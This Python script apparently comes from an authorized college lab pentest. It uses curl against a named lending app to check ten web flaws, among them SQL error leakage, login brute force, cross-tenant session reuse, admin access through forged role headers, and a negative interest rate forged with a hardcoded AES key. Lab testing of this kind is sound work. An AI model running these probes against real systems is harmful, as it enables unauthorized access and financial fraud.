#!/usr/bin/env python3
"""FlexiCred s15 - authorized college lab. Tester: Sarthi (sarthi.darji8, self-registered - NOT demo).

Tests 10 ADDITIONAL findings beyond the assignment's listed 10
(SQLi, LFI, SSRF, file-upload-RCE, stored XSS/CSRF, client-side AES key,
CWE-656 frontend enum, IDOR, registration verification bypass, maker-checker BAC).

Domain only (https://s15.loan.flexicred.world, no --resolve IP override),
cookie jar ./f10.jar in cwd (Windows-safe), UTF-8 stdout.

Run on your machine:  python .\test_findings10.py
Prints one PASS/FAIL/INFO line per check + a summary table at the end.
"""
import subprocess, json, sys, time
try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass

H     = "s15.loan.flexicred.world"
JAR   = "f10.jar"
USER  = "sarthi.darji8"
PASS  = "REDACTED_PASSWORD"
AES_KEY = "0f1e2d3c4b5a69788796a5b4c3d2e1f0"   # hardcoded in app.js (client-side-encryption finding)

def sh(args, t=20):
    try:
        p = subprocess.run(args, capture_output=True, text=True, timeout=t)
        return p.stdout
    except Exception:
        return ""

def req(method, path, body=None, headers=None, cookie=True, save=False, extra=None):
    """(code, body, response_headers) against https://H - domain only."""
    args = ["curl","-sk","-m","20","-D","-","-o","-","-w","\n<<<HTTP:%{http_code}>>>",
            "-X",method, f"https://{H}{path}"]
    if save:  args += ["-c", JAR]
    if cookie: args += ["-b", JAR]
    if body is not None:
        args += ["-H","content-type: application/json","--data", json.dumps(body)]
    for k, v in (headers or {}).items():
        args += ["-H", f"{k}: {v}"]
    if extra: args += extra
    out = sh(args)
    code = ""
    if "<<<HTTP:" in out:
        out, code = out.rsplit("<<<HTTP:", 1)
        code = code.strip(">\n ")
    if "\r\n\r\n" in out:  hdrs, btxt = out.split("\r\n\r\n", 1)
    elif "\n\n" in out:    hdrs, btxt = out.split("\n\n", 1)
    else:                  hdrs, btxt = out, ""
    return code, btxt, hdrs

def aes_ecb_b64(plaintext):
    p = subprocess.run(["openssl","enc","-aes-128-ecb","-K",AES_KEY,"-nosalt","-base64"],
                       input=plaintext.encode(), capture_output=True)
    return p.stdout.decode().strip()

RESULTS = []
def report(fid, name, status, detail):
    RESULTS.append((fid, name, status, detail))
    print(f"[{status:4}] F{fid:<2} {name:<58} {detail}", flush=True)

def get_jsessionid():
    try:
        for line in open(JAR, encoding="utf-8", errors="replace"):
            if "JSESSIONID" in line:
                return line.strip().split("\t")[-1]
    except Exception:
        pass
    return ""

def main():
    print(f"=== 10 additional findings test - https://{H} - tester {USER} ===\n")

    # ---- login (own account) ----
    code, body, hdrs = req("POST", "/api/auth/login",
                           {"username":USER,"password":PASS,"admin":False}, cookie=False, save=True)
    report(0, "login as self-registered account", "INFO" if code=="200" else "FAIL", f"HTTP {code}")
    jsid = get_jsessionid()

    # ---- F5: session cookie flags ----
    sc = [l for l in hdrs.splitlines() if l.lower().startswith("set-cookie")]
    flags = "; ".join(sc) if sc else "(no Set-Cookie)"
    missing = [f for f in ("httponly","secure","samesite") if f not in flags.lower()]
    report(5, "JSESSIONID cookie flags (Secure/HttpOnly/SameSite)",
           "FAIL" if missing else "PASS", f"missing: {missing or 'none'}")

    # ---- F6/F7: security headers + version disclosure on / ----
    c2, b2, h2 = req("GET", "/", cookie=False)
    hl = h2.lower()
    miss_hdr = [h for h in ("content-security-policy","x-frame-options","x-content-type-options",
                            "strict-transport-security","referrer-policy") if h not in hl]
    server = next((l.strip() for l in h2.splitlines() if l.lower().startswith("server:")), "(none)")
    report(6, "security headers on /", "FAIL" if miss_hdr else "PASS", f"missing: {miss_hdr or 'none'}")
    report(7, "Server/tech version disclosure", "FAIL" if ("nginx" in hl or "server:" in hl) else "PASS", server)

    # ---- F2: verbose error disclosure (induce error, no LFI needed) ----
    c3, b3, _ = req("GET", "/api/requests/search?q=%27")   # q='
    leaked = [m for m in ("BadSqlGrammarException","RawRequestDao","shop_s15","LIKE","SELECT") if m in b3]
    report(2, "verbose 500 error leaks SQL/schema/stack", "FAIL" if c3=="500" and leaked else "PASS",
           f"HTTP {c3}, leaked markers: {leaked}")

    # ---- F1: cross-tenant session reuse ----
    hits = []
    for t in ["s10","s12","s13","s14","s16","s17"]:
        url = f"https://{t}.loan.flexicred.world/api/auth/me"
        out = sh(["curl","-sk","-m","12","-o","-","-w","\n%{http_code}", url,
                  "-H", f"Cookie: JSESSIONID={jsid}"])
        code2 = out.rsplit("\n",1)[-1].strip() if "\n" in out else "?"
        if code2 == "200":
            hits.append(t)
    report(1, "cross-tenant JSESSIONID reuse (s10-s17)", "FAIL" if hits else "PASS",
           f"session valid on: {hits or 'none'}")

    # ---- F4: no rate limiting on login / OTP verify ----
    codes = []
    for i in range(25):
        c4, _, _ = req("POST", "/api/auth/login",
                       {"username":USER,"password":"wrongpass","admin":False}, cookie=False)
        codes.append(c4)
    limited = any(c in ("429","423") for c in codes) or len(set(codes)) > 2
    report(4, "brute-force: 25 bad logins, no 429/lockout", "FAIL" if not limited else "PASS",
           f"codes seen: {sorted(set(codes))}")

    # ---- F10: user enumeration via login + forgot ----
    cA, bA, _ = req("POST", "/api/auth/login", {"username":"no_such_user_zzz","password":"x","admin":False}, cookie=False)
    cB, bB, _ = req("POST", "/api/auth/login", {"username":USER,"password":"wrongpass","admin":False}, cookie=False)
    enum = (bA != bB) or (cA != cB)
    cC, bC, _ = req("POST", "/api/auth/forgot", {"email":"no_such_zzz@example.in"}, cookie=False)
    cD, bD, _ = req("POST", "/api/auth/forgot", {"email":"admin@flexicredit.test"}, cookie=False)
    enum2 = (bC != bD) or (cC != cD)
    report(10, "user enumeration (login error / forgot response)", "FAIL" if (enum or enum2) else "PASS",
           f"login {cA}/{cB} differ={enum}; forgot {cC}/{cD} differ={enum2}")

    # ---- F3: X-Forwarded-For accepted (spoofable client IP) ----
    c5, b5, _ = req("GET", "/api/auth/me", headers={"X-Forwarded-For":"1.2.3.4","X-Real-IP":"1.2.3.4"})
    report(3, "app accepts X-Forwarded-For / X-Real-IP (IP spoofing)", "INFO" if c5=="200" else "PASS",
           f"HTTP {c5} with spoofed XFF - check audit log shows 1.2.3.4")

    # ---- F8: server trusts client-encrypted value (negative rate) ----
    c6, b6, _ = req("GET", "/api/auth/me")
    try:
        csrf = json.loads(b6).get("csrfToken","")
    except Exception:
        csrf = ""
    app_body = {"type":"Business","amount":500000,"tenureMonths":12,
                "repaymentFrequency":"Monthly","repaymentMethod":"Net Banking",
                "repaymentAccount":"demo","upiId":"","documents":[],
                "purpose":"findings10-test","interestRateEnc":aes_ecb_b64("-5"),
                "confirmAccuracy":True,"acceptTerms":True,"consentProcessing":True,"noGuarantee":True}
    c7, b7, _ = req("POST", "/api/applications", app_body,
                    headers={"x-csrf-token":csrf} if csrf else None)
    neg = ("annualRate" in b7 and "-5" in b7) or c7 == "200"
    report(8, "negative interest rate accepted (no server-side range check)",
           "FAIL" if neg else "PASS", f"HTTP {c7} :: {b7[:120]}")

    # ---- F9: admin endpoints with customer session / role headers ----
    c8, b8, _ = req("GET", "/api/admin/summary")
    c9, b9, _ = req("GET", "/api/admin/summary", headers={"X-Role":"admin","X-Admin":"true"})
    c10, b10, _ = req("PATCH", "/api/admin/applications/1/status", {"status":"Approved"},
                      headers={"x-csrf-token":csrf,"X-Role":"admin"} if csrf else {"X-Role":"admin"})
    hit = [x for x, c in (("summary",c8),("summary+X-Role",c9),("PATCH status",c10)) if c == "200"]
    report(9, "admin API reachable with customer session/role headers", "FAIL" if hit else "PASS",
           f"200 on: {hit or 'none'} ({c8}/{c9}/{c10})")

    # ---- F1b: logout does not invalidate session server-side ----
    c11, _, _ = req("POST", "/api/auth/logout", {})
    c12, b12, _ = req("GET", "/api/auth/me")
    report(1, "logout leaves JSESSIONID valid (no server-side invalidation)",
           "FAIL" if c12 == "200" else "PASS", f"after logout /api/auth/me -> HTTP {c12}")

    print("\n===== SUMMARY =====")
    for fid, name, status, detail in RESULTS:
        print(f"F{fid:<2} [{status:4}] {name}")
    vuln = [r for r in RESULTS if r[2] == "FAIL"]
    print(f"\n{vuln and len(vuln) or 0} confirmed vulnerable / {len(RESULTS)} checks   (tester: {USER}, target https://{H})")

if __name__ == "__main__":
    main()
